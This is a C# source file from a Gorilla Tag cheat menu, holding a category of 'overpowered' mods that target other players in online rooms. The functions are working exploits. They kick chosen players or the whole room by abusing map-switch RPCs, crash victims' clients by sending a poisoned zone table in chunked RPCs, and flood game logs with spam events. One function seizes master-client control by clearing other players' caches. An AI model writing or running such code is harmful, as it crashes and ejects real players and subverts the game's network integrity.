/*
 * ii's Stupid Menu  Modules/Categories/Overpowered.MasterMods.cs
 * A mod menu for Gorilla Tag with over 2000+ mods
 *
 * Copyright (C) 2026  Goldentrophy Software
 * https://tianjo.cc/goldentrophy/iis.Stupid.Menu
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */

using GorillaGameModes;
using GorillaTag;
using GorillaTagScripts;
using GorillaTagScripts.VirtualStumpCustomMaps;
using Photon.Pun;
using Photon.Realtime;
using iiMenu.Core;
using iiMenu.Extensions;
using iiMenu.Libraries.Core;
using iiMenu.Libraries.Entities;
using iiMenu.Libraries.Interface;
using iiMenu.Libraries.Networking;
using iiMenu.Modules.Classes;
using System;
using System.Collections.Generic;
using System.Linq;
using UnityEngine;
using static iiMenu.Core.Security;
using static iiMenu.Extensions.GameObj;
using static iiMenu.Extensions.Players;
using static iiMenu.Extensions.Random;
using static iiMenu.Frontend.Prompts;
using static iiMenu.Libraries.Controls.Controllers;
using static iiMenu.Libraries.Networking.GameModes;
using static iiMenu.Libraries.Networking.Serialization;
using static iiMenu.Modules.Classes.GunLibrary;
using Random = UnityEngine.Random;

namespace iiMenu.Modules.Categories
{
    public static partial class Overpowered
    {
        // Credits to Malachi_New <@1276116949893517363>
        public static void VIMKickGun()
        {
            if (!References.LocalRig.IsVIMSubscriber())
            {
                PromptSingle("You are not a VIM subscriber, so this mod will not function.");
                Manager.GetIndex("VIM Kick Gun").SetEnabled(false);
                return;
            }
            GunLibrary.Target(gunTarget =>
            {
                RoomControls.KickPlayer(gunTarget.GetPlayer().ActorNumber);
            });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void VIMKickAll()
        {
            if (!References.LocalRig.IsVIMSubscriber())
            {
                PromptSingle("You are not a VIM subscriber, so this mod will not function.");
                return;
            }
            ManagerRegistry.NetworkSystem.PlayerListOthers.ForEach(p => RoomControls.KickPlayer(p.ActorNumber));
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void VirtualStumpKickGun()
        {
            if (!Networking.InRoom)
            {
                Overpowered.id = null;
                return;
            }

            if (!PhotonNetwork.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                Manager.GetIndex("Virtual Stump Kick Gun").SetEnabled(false);
                return;
            }

            if (Overpowered.id == null && Time.time > Overpowered.setMapDelay)
            {
                Overpowered.setMapDelay = Time.time + 1f;

                if (CustomMapsTerminal.GetDriverID() != PhotonNetwork.LocalPlayer.ActorNumber)
                {
                    Notifications.SendFormat("purple", "VSTUMP", "Gaining control of the terminal, please wait...");
                    Overpowered.BecomeDriver();
                    return;
                }

                if (CustomMapManager.IsRemotePlayerInVirtualStump(Networking.LocalPlayer.UserId))
                {
                    Overpowered.id = CustomMaps.Manager.currentMapId == 4977315 ? 5024157 : 4977315;

                    ManagerRegistry.VirtualStumpSerializer.photonView.RPC("UpdateScreen_RPC", lockTarget.GetPhotonPlayer(), new object[]
                    {
                        6,
                        Overpowered.id,
                        CustomMapsTerminal.GetDriverID()
                    });
                    Notifications.SendFormat("green", "SUCCESS", "You now have access to use the gun.");
                }
                else
                    Notifications.SendFormat("red", "ERROR", "Please temporarily enter the Virtual Stump.");
            }

            if (Overpowered.id != null)
            {
                GunLibrary.Target(gunTarget =>
                {
                    ManagerRegistry.VirtualStumpSerializer.photonView.RPC("SetRoomMap_RPC", lockTarget.GetPhotonPlayer(), Overpowered.id.Value);
                });
            }
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void VirtualStumpKickAll()
        {
            if (!Networking.InRoom)
            {
                Overpowered.id = null;
                return;
            }

            if (!PhotonNetwork.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                Manager.Toggle("Virtual Stump Kick All");
                return;
            }

            if (Overpowered.id == null && Time.time > Overpowered.setMapDelay)
            {
                Overpowered.setMapDelay = Time.time + 1f;

                if (CustomMapsTerminal.GetDriverID() != PhotonNetwork.LocalPlayer.ActorNumber)
                {
                    Notifications.SendFormat("purple", "INFO", "Gaining control of the terminal, please wait...");
                    Overpowered.BecomeDriver();
                    return;
                }

                if (CustomMapManager.IsRemotePlayerInVirtualStump(Networking.LocalPlayer.UserId))
                {
                    Overpowered.id = CustomMaps.Manager.currentMapId == 4977315 ? 5024157 : 4977315;

                    ManagerRegistry.VirtualStumpSerializer.photonView.RPC("UpdateScreen_RPC", RpcTarget.Others, new object[]
                    {
                        6,
                        Overpowered.id,
                        CustomMapsTerminal.GetDriverID()
                    });
                    Notifications.SendFormat("purple", "INFO", "Kicking...");
                }
                else
                    Notifications.SendFormat("red", "ERROR", "Please temporarily enter the Virtual Stump.");
            }

            ManagerRegistry.VirtualStumpSerializer.photonView.RPC("SetRoomMap_RPC", RpcTarget.Others, Overpowered.id.Value);

            Notifications.SendFormat("green", "SUCCESS", "Successfully kicked others.");
            Manager.Toggle("Virtual Stump Kick All");
        }

        #region Zone Table Crash

        // Credits to Malachi_New <@1276116949893517363>
        public static void ZoneTableCrashGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                GameEntityManager manager = ManagerRegistry.GameEntityManager;
                if (manager == null)
                    return;

                SendPoisonedZoneTable(manager, gunTarget.GetPhotonPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void ZoneTableCrashAll()
        {
            GameEntityManager manager = ManagerRegistry.GameEntityManager;
            if (manager == null)
                return;

            foreach (Player player in PhotonNetwork.PlayerList.Where(p => !p.IsLocal))
                SendPoisonedZoneTable(manager, player);
        }

        private const int ZoneTableChunkSize = 512;

        private static void SendPoisonedZoneTable(GameEntityManager manager, Player victim)
        {
            if (victim == null)
                return;

            byte[] poisoned;
            using (System.IO.MemoryStream stream = new System.IO.MemoryStream())
            {
                using (System.IO.BinaryWriter writer = new System.IO.BinaryWriter(stream))
                {
                    writer.Write(0);

                    List<IGameEntityZoneComponent> components = manager.zoneComponents;
                    if (components != null)
                    {
                        for (int i = 0; i < components.Count; i++)
                            components[i].SerializeZoneData(writer);
                    }

                    writer.Write(int.MaxValue);
                    writer.Flush();

                    poisoned = Ionic.Zlib.GZipStream.CompressBuffer(stream.ToArray());
                }
            }

            NetworkView netView = manager.GetComponent<NetworkView>();
            if (netView == null)
                return;

            byte[] chunk = new byte[ZoneTableChunkSize];
            int sent = 0;
            int packet = 0;
            while (sent < poisoned.Length)
            {
                int size = Mathf.Min(ZoneTableChunkSize, poisoned.Length - sent);
                Array.Copy(poisoned, sent, chunk, 0, size);

                netView.SendRPC("SendTableDataRPC", ManagerRegistry.NetworkSystem.GetPlayer(victim), packet, poisoned.Length, chunk);

                sent += size;
                packet++;
            }

            RPCProtection();
        }

        #endregion

        public static void TargetSpam()
        {
            if (Networking.IsMasterClient)
            {
                foreach (HitTargetNetworkState hitTargetNetworkState in GetAllType<HitTargetNetworkState>())
                {
                    hitTargetNetworkState.hitCooldownTime = 0;
                    hitTargetNetworkState.TargetHit(Vector3.zero, Vector3.zero);
                }
            }
            else Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        #region Shooting Gallery Targets

        public static void SetTargetScore(HitTargetNetworkState target, int score, float cooldown = 0.69f, bool audio = true)
        {
            if (!Networking.InRoom || Networking.IsMasterClient)
            {
                if (Time.time <= target.nextHittableTimestamp)
                    return;

                GorillaTag.WatchableIntSO scoreSO = target.networkedScore;
                if (scoreSO == null)
                    return;

                int value = score == 6767 ? scoreSO.Value + 1 : score;
                if (audio)
                    target.PlayAudio(scoreSO.Value, value);
                scoreSO.Value = value;
                target.nextHittableTimestamp = Time.time + cooldown;
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void HitTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, 6767);
            });

        public static void HitAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, 6767);
        }

        public static void SpazTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, Random.Range(int.MinValue, int.MaxValue));
            });

        public static void SpazAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, Random.Range(int.MinValue, int.MaxValue), 0f, false);
        }

        public static void BreakTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, int.MinValue);
            });

        // Credits to Malachi_New <@1276116949893517363>
        public static void BreakAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, int.MinValue, 0f, false);
        }

        public static void ResetTargetGun() =>
            GunLibrary.Point(pointer =>
            {
                HitTargetNetworkState target = pointer.GetComponentInParent<HitTargetNetworkState>();
                if (target != null)
                    SetTargetScore(target, 0);
            });

        public static void ResetAllTargets()
        {
            foreach (HitTargetNetworkState target in GetAllType<HitTargetNetworkState>())
                SetTargetScore(target, 0, 0f, false);
        }

        #endregion

        // Credits to Malachi_New <@1276116949893517363>
        public static void SpazRankedState()
        {
            if (Time.time < rankedStateSpazDelay) return;
            rankedStateSpazDelay = Time.time + 0.149f;

            Master.SetRankedThreshold(0.001f);
        }

        private static float rankedStateSpazDelay;

        #region Log Spam

        private static bool logSpamActive;
        private static GorillaNetworking.GorillaNetworkJoinTrigger[] joinTriggers;

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamAll()
        {
            if (!logSpamActive)
            {
                logSpamActive = true;
                joinTriggers = GetAllType<GorillaNetworking.GorillaNetworkJoinTrigger>();
            }

            References.LocalRig.enabled = false;
            if (joinTriggers != null && joinTriggers.Length > 0)
                References.LocalRig.transform.position = joinTriggers[Random.Range(0, joinTriggers.Length)].transform.position;
        }

        public static void DisableLogSpamAll()
        {
            if (logSpamActive)
            {
                References.LocalRig.enabled = true;
                logSpamActive = false;
            }
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamTargets()
        {
            if (!Networking.InRoom || Networking.IsMasterClient)
            {
                List<HitTargetNetworkState> targets = GetAllType<HitTargetNetworkState>().ToList();
                bool someoneInMaps = Players.ActiveRigs.Any(rig =>
                {
                    GTZone zone = rig.zoneEntity.currentZone;
                    return zone == GTZone.forest || zone == GTZone.canyon || zone == GTZone.mountain;
                });

                if (!someoneInMaps)
                {
                    Notifications.SendFormat("red", "ERROR", "Someone must be in forest, canyons, or mountains.");
                    return;
                }

                foreach (HitTargetNetworkState target in targets)
                {
                    target.hitCooldownTime = 0;
                    target.TargetHit(Vector3.zero, Vector3.zero);
                    target.TargetHit(Vector3.zero, Vector3.zero);
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamVoice()
        {
            if (!Networking.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in a room.");
                return;
            }

            var client = Photon.Voice.PUN.PhotonVoiceNetwork.Instance.Client;
            object[] eventData = new object[]
            {
                (byte)0,
                (byte)1,
                new object[] { new Dictionary<byte, object> { { 1, 0 }, { 2, 0 }, { 3, 0 }, { 4, PluginInfo.DiscordInvite }, { 5, 0 } } }
            };

            client.OpRaiseEvent((byte)202, eventData, new Photon.Realtime.RaiseEventOptions { Receivers = Photon.Realtime.ReceiverGroup.All }, new ExitGames.Client.Photon.SendOptions { Reliability = false, Channel = 0 });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamBlocks()
        {
            if (!Networking.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                return;
            }

            if (!Players.ActiveRigs.Any(rig => rig.zoneEntity.currentZone == GTZone.monkeBlocks))
            {
                Notifications.SendFormat("red", "ERROR", "Someone must be in monke blocks.");
                return;
            }

            iiMenu.Libraries.Entities.Blocks.CreatePiece(-741198570,
                References.LocalRig.transform.position, Quaternion.identity, 0);
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamEntities(int hash)
        {
            GTZone zone = References.LocalRig.zoneEntity.currentZone;
            if (zone != GTZone.ghostReactor && zone != GTZone.ghostReactorDrill && zone != GTZone.ghostReactorTunnel && ManagerRegistry.GorillaGameManager.GameType() != GameModeType.SuperInfect)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in ghost reactor or a super infection gamemode.");
                return;
            }

            GameEntityManager manager = GameEntityManager.GetManagerForZone(zone);
            if (manager == null)
                return;

            for (int i = 0; i < 50; i++)
                iiMenu.Libraries.Entities.GameEntities.CreateItem(RpcTarget.All, hash,
                    References.LocalRig.transform.position + new Vector3(0f, 25f, 0f),
                    Quaternion.identity, Vector3.zero, Vector3.zero, manager: manager);
        }

        #endregion

        public static void SetMasterClientByKick()
        {
            if (Networking.IsMasterClient)
                return;

            int myActor = PhotonNetwork.LocalPlayer.ActorNumber;

            foreach (Player player in PhotonNetwork.PlayerList.Where(p => p.ActorNumber < myActor).OrderByDescending(p => p.ActorNumber))
                PhotonNetwork.OpRemoveCompleteCacheOfPlayer(player.ActorNumber);

            RPCProtection();
        }
    }
}